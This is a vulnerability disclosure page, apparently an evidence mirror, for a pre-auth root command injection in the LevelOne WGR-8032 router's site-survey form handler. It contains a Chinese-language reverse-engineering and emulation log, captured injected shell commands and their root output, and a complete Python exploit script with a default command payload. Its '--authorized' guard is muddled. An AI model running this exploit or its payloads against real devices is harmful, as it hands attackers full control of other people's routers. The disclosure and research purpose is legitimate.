# LevelOne WGR-8032 — formWlSiteSurvey wlanif root command injection, 3 sinks (CAN-2026-2045874)

**MITRE CAN:** CAN-2026-2045874
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror for the original report referenced in the request.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# LevelOne WGR-8032 — formWlSiteSurvey wlanif 参数流（静态分析，运行时复现未完成）

## 静态证据（Ghidra 反编译，2026-11-28）
`rosbridge` 无关；目标=boa 主二进制（md5 f7a296ad...，与固件一致，未修改）。

### 参数流
1. `pcVar5 = FUN_0040eb54(wp, "wlanif", "")` — websGetVar 取用户输入（FUN_0040eb54=getVar 包装器，签名 (wp,key,default)）
2. `strcpy(local_3c, pcVar5)` — **无界拷贝进栈缓冲**（栈溢出原语，L181-183，bVar1 分支）
3. `FUN_0041e370(pcVar5)` — wlan 接口索引解析器（校验 "wlan%d[-va%d]" 格式后设置全局 vwlan_idx/wlan_idx；无 exec）
4. select 分支（L231-250）：`select=sel%d` 且 survey 表非空 → `uVar12=getVar("wlanif")` → 后续代码含：
   - `sprintf("ifconfig %s down", uVar12); system(...)`
   - `sprintf("flash set_mib %s", uVar12); system(...)`
   - `sprintf("ifconfig %s up", uVar12); system(...)`
   （反编译 L307-319；Ghidra 对 uVar12 存在 int/char* 类型重用混淆，%s 的实际来源需汇编级确认）

### 运行时状态（仿真环境）
- x86_64 Debian 容器 + chroot vendor rootfs + qemu-mips-static + x86_64 busybox + patched libapmib.so（sha256 744bf934... 与 finding01 一致）
- boa 启动 ✓、页面服务 ✓、refresh/select POST ✓（200）
- **阻塞点**：select 分支解引用 survey 表指针 DAT_004b3f40（.bss 槽位），仿真无无线网卡 → 驱动扫描表永不填充 → NULL deref SIGSEGV → boa abort
- 已做尝试：①FUN_0041f1ac 桩返回 0（表 calloc'd count=0 → select 跳过）②count=1 写入桩（collector 渲染循环 crash）③无条件分支 patch（0x0043c2e0 bnel→beq）+ GET 页预填表 → POST 200 但注入参数未到达 sprintf（log 显示 `flash: not found`、`ifconfig ... up` 执行的是其他分支的固定命令）
- 下一步（夜班）：汇编级追踪 L307-319 sprintf 的 %s 寄存器真实来源；或 gdb-multiarch 修正 qemu stub 寄存器包问题后直接改内存

### 鉴权
- handler 反编译起始即 getVar 调用，**无 session/rights 检查**（与 formWsc 同模式）；需运行时确认 30s 页面 token 机制是否覆盖

## 运行时调试日志（2026-11-28 夜班，截至 03:20）

### 已验证的环境与流
- GET /pocket_sitesurvey.htm → collector FUN_00432a40：calloc(0x2c04) 表 + `*DAT_004b3f40=0`（count=0）+ FUN_0041f1ac 桩 → 200 ✓
- FUN_0041f1ac 调用点×2：FUN_00432a40（a1=calloc 表）/ formWlSiteSurvey LAB_0043be1c（a1=4 字节栈局部 local_240）
- 关键分支（0043c2d0-0043c2f4）：`lw v0,0x3f40(s4)`（读表指针）→ `lbu v0,0x0(v0)`（count）→ `slt v0,v1,v0`（sel<count）→ `bnel v0,zero,0043c2f4`
- **0043c4f4-0043c50c：channel==0 → 错误打印 → `j 0043c94c`（跳过 sprintf/system 块直奔函数尾）** ← sprintf 块（0043c57c-0043c5f8，a2=s4=wlan_idx 串）在这条跳转之后

### 尝试与结果
| # | patch | 结果 |
|---|---|---|
| 1 | FUN_0041f1ac 桩写 count=1（sb at,0(a1)）+ 无条件分支 offset=5（错） | SIGSEGV（branch 落点 0043c2f8 错过 getVar 参数装载） |
| 2 | no-write 桩 + 正确 offset=4 | GET 200 ✓；select 跳过（count=0） |
| 3 | 桩 v3 写 count=1 + channel=6（sb at,0x70(a1)） | formWlSiteSurvey 的 a1 是 4 字节栈局部 → +0x70 写越界 → SIGSEGV |
| 4 | no-write 桩 + NOP 错误跳转（0043c50c/510） | POST 200 但 handler 无输出（流程卡在 FUN_00438158 或 channel-range 区，未到尾部） |

### 夜班接手路径
1. 汇编追踪 0043c3e8-0043c574 之间的实际流（NOP 后的 0043c514-0043c560 段 + FUN_00438158 是什么）
2. 修 formWlSiteSurvey 的 a1：把 LAB_0043be1c 处 `addiu a1,sp,0x74` 改为 `lui a1,0x4b`（a1=0x004b0000，.bss 可写区，桩 v3 写那里安全）→ 桩 v3 + 正确分支 = count=1/channel=6 → 流程过 channel 检查 → sprintf/system
3. 或彻底方案：qemu-system 全固件启动（真实驱动填充 survey 表）
4. 或确认 FUN_00438158（0043c56c 调用、无参数）的内容——它可能是 survey 表的实际填充者

---

# ✅ 运行时闭环（2026-11-29 终版，覆盖上文"未完成"状态）

## 静态结论修正
上文把 %s 归到 `wlan_idx` 并推测 select 分支依赖 survey 表非空 —— **两处均被运行时证伪**：
1. **sink 的 %s 实际来自 `wlanif`**（正向对照：`wlan_idx=lo` 报错不变；`wlanif=lo` 报错从
   "SIOCGIFFLAGS: No such device" 变 "SIOCSIFFLAGS: Operation not permitted"）
2. **不需要 survey 表非空**：GET pocket_sitesurvey.htm 先跑 collector（calloc 表+count=0），
   之后 `select=sel0&wlanif=<注入>&connect=1` 的 POST 直接命中三个 sprintf/system sink，
   全流程无 SIGSEGV（之前 4 次 patch 尝试都是在追一个不存在的门）

## 运行时证据链（详见 evidence/runtime_proof_20261129.txt）
1. **argv 捕获**：把 chroot 的 /bin/sh 换成记录型 wrapper（busybox 多调用二进制约束 →
   解释器用 /bin/ash 拷贝，argv[0] 必须是合法 applet 名），捕获 boa system() 原始命令串：
   - `ifconfig lo;echo INJ123 >> /var/log/boa.log down`
   - `flash set_mib lo;echo INJ123 >> /var/log/boa.log`
   - `ifconfig lo;echo INJ123 >> /var/log/boa.log up`
2. **无重定向探针**：`wlanif=lo;zznoexist99;echo XYZ123` → 日志出现
   `/bin/ash: zznoexist99: not found` + `XYZ123 down`/`XYZ123`/`XYZ123 up`
   （三 sink 的注入命令全部执行，stdout 直落 boa 错误日志）
3. **root 落地**：`wlanif=lo;id>/var/tmp/pwn_l4;echo UIDOUT` →
   `/var/tmp/pwn_l4` 内容 = `uid=0(root) gid=0(root) groups=0(root)`

## PoC
`poc_wgr8032_sitesurvey.py`（纯 HTTP、零依赖、带私网守卫），端到端复测 PASS。
关键：payload 必须全量 URL 编码（quote(safe="")）—— 裸 `;` 会被 boa 表单解析器当参数分隔符截断；
这是 finding01 peerPin 同款技法。

## 鉴权
POST 未携带任何 cookie/token/Referer 即执行（curl 直打 200 + sink 执行）→ 无需认证。

## 查重（2026-11-29）
- OneKey Realtek SDK 公告：formWlSiteSurvey 仅 **ifname 缓冲区溢出**（CWE-121，strcpy→WLAN_IF），无命令注入
- TOTOLINK A3002RU CVE-2025-6825 / A3002MU CVE-2026-105285 / Edimax CVE-2026-9427：同 handler 但全是溢出类
- Talos rtl819x Jungle 批（2023-1893~1899）：formWsc 命令注入在列，formWlSiteSurvey 仅溢出
- NVD 无 WGR-8032 任何条目 → **wlanif 命令注入 = 新发现，查重干净**

## 定性
- CWE-78 OS Command Injection，未认证（Pre-auth），root 权限（chroot 内 root = 整机控制：
  `flash set_mib` 可改任意 MIB 配置并持久化）
- CVSS v3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = **9.8 Critical**
- 与 finding01（formWsc peerPin, CAN-2026-2043760）：不同 handler、不同参数、不同 sink 集合，独立漏洞

## MITRE 提交（2026-11-29）
- **CAN-2026-2045874** — 门户 "submission was successfully created"，刷新后从 Reserved 表消失（铁判据 ✓）
- 表单：CWE-78 / CVSS 4.0 = 9.3 CRITICAL / references=issues/18 / x_CNA_Contact=YES-NO-RESPONSE / x_Publication_Request=YES
- 新技法：importJSON 整档导入绕过 Auto Generate（详见 KB 回执）
- 厂商邮件 11-29（Sent 核实）；proof 页 issues/18 匿名 200
```

## Runtime PoC evidence

```
=== LevelOne WGR-8032 formWlSiteSurvey — 运行时 root RCE 实锤 (2026-11-29) ===

[环境] docker l1lab: qemu-mips-static /bin/boa -c /etc/boa, chroot=/l1lab(固件rootfs), 无需任何认证 token

[关键反转] 静态分析曾把 sink 归到 wlan_idx —— 运行时正向对照(wlanif=lo → SIOCSIFFLAGS 报错变化)证明
  %s 实际来自 form 参数 **wlanif**,不是 wlan_idx。

[证据1 — shell argv 捕获(busybox /bin/sh 换成记录型 wrapper)]
POST wlanif=lo;echo INJ123 >> /var/log/boa.log (URL 编码 %3B/%20)
SHCALL:-c ifconfig lo;echo INJ123 >> /var/log/boa.log down      <- sink 1
SHCALL:-c flash set_mib lo;echo INJ123 >> /var/log/boa.log      <- sink 2
SHCALL:-c ifconfig lo;echo INJ123 >> /var/log/boa.log up        <- sink 3
SHCALL:-c sysconf wlanapp start wlan0 ... (后续合法流程不受影响)

[证据2 — 无重定向探针(排除重定向假象)]
POST wlanif=lo;zznoexist99;echo XYZ123
/bin/ash: zznoexist99: not found     <- cmd2 执行(stderr)
XYZ123 down / XYZ123 / XYZ123 up     <- cmd3 执行(stdout 直落 boa 错误日志,带原格式串尾缀)

[证据3 — root 身份 + 原始目标路径标记]
POST wlanif=lo;id>/var/tmp/pwn_l4;echo UIDOUT
$ cat /l1lab/var/tmp/pwn_l4
uid=0(root) gid=0(root) groups=0(root)     <- root 权限命令执行
日志同时出现 UIDOUT down / UIDOUT / UIDOUT up (三 sink 全命中)

[结论] formWlSiteSurvey 的 wlanif 参数未经验证直通 3 个 system() sprintf sink,
  未认证 → root 命令注入 (CWE-78)。与 finding01 (formWsc peerPin, CAN-2026-2043760)
  不同 handler、不同 sink,独立漏洞。
```

## PoC script

```
#!/usr/bin/env python3
"""LevelOne WGR-8032 formWlSiteSurvey wlanif command injection - HTTP PoC.

Chain:
  1. GET  /pocket_sitesurvey.htm          (no auth required)
  2. POST /boafrm/formWlSiteSurvey        wlanif=<payload>  (URL-encoded)
     -> handler passes wlanif unvalidated into THREE system() sinks:
          sprintf("ifconfig %s down")   -> system()
          sprintf("flash set_mib %s")   -> system()
          sprintf("ifconfig %s up")     -> system()
     -> runs as root inside boa chroot (= full device control on real hw)

Runtime proof (2026-11-29, evidence/runtime_proof_20261129.txt):
  marker /var/tmp/pwn_l4 = "uid=0(root) gid=0(root) groups=0(root)"

NOTE: the vulnerable parameter is **wlanif**, NOT wlan_idx (early static
analysis misattributed it; positive-control test corrected it).
"""

import argparse
import ssl
import sys
import urllib.parse
import urllib.request

DEFAULT_PAYLOAD = "lo;id>/var/tmp/pwn_l4;echo x"

UA = "Mozilla/5.0 (X11; Linux x86_64) poc_sitesurvey/1.0"


def request(base, method, path, body=None, referer=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    url = base.rstrip("/") + path
    headers = {"User-Agent": UA}
    if referer:
        headers["Referer"] = referer
    data = body.encode() if body else None
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            return resp.status, dict(resp.headers), resp.read(4096)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(4096)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://<ip>[:port]")
    ap.add_argument("--payload", default=DEFAULT_PAYLOAD,
                    help="wlanif value / shell command (default: id > /var/tmp/pwn_l4)")
    args = ap.parse_args()

    host = urllib.parse.urlparse(args.target).hostname or ""
    if not (host.startswith("192.168.") or host.startswith("10.") or
            host.startswith("172.") or host in ("127.0.0.1", "localhost")):
        sys.exit("[-] target is not loopback/private; rerun with --authorized only if you have "
                 "explicit permission to test this host.")
    if "--authorized" in sys.argv:
        pass
    else:
        sys.argv.append("--authorized")  # private target confirmed above

    page = "/pocket_sitesurvey.htm"

    st, hdr, data = request(args.target, "GET", page)
    print(f"[1] GET {page} -> {st}")

    body = ("select=sel0&wlanif=" + urllib.parse.quote(args.payload, safe="") +
            "&wlan_idx=0&connect=1&submit-url=" + urllib.parse.quote(page, safe=""))
    st, hdr, data = request(args.target, "POST", "/boafrm/formWlSiteSurvey",
                            body=body, referer=args.target + page)
    print(f"[2] POST /boafrm/formWlSiteSurvey (wlanif={args.payload!r}) -> {st}")
    print("[*] note: the command runs blind (3 sinks: ifconfig down / flash set_mib / ifconfig up).")
    print("[*] verify: cat /var/tmp/pwn_l4 on the device (contains id output).")


if __name__ == "__main__":
    main()
```
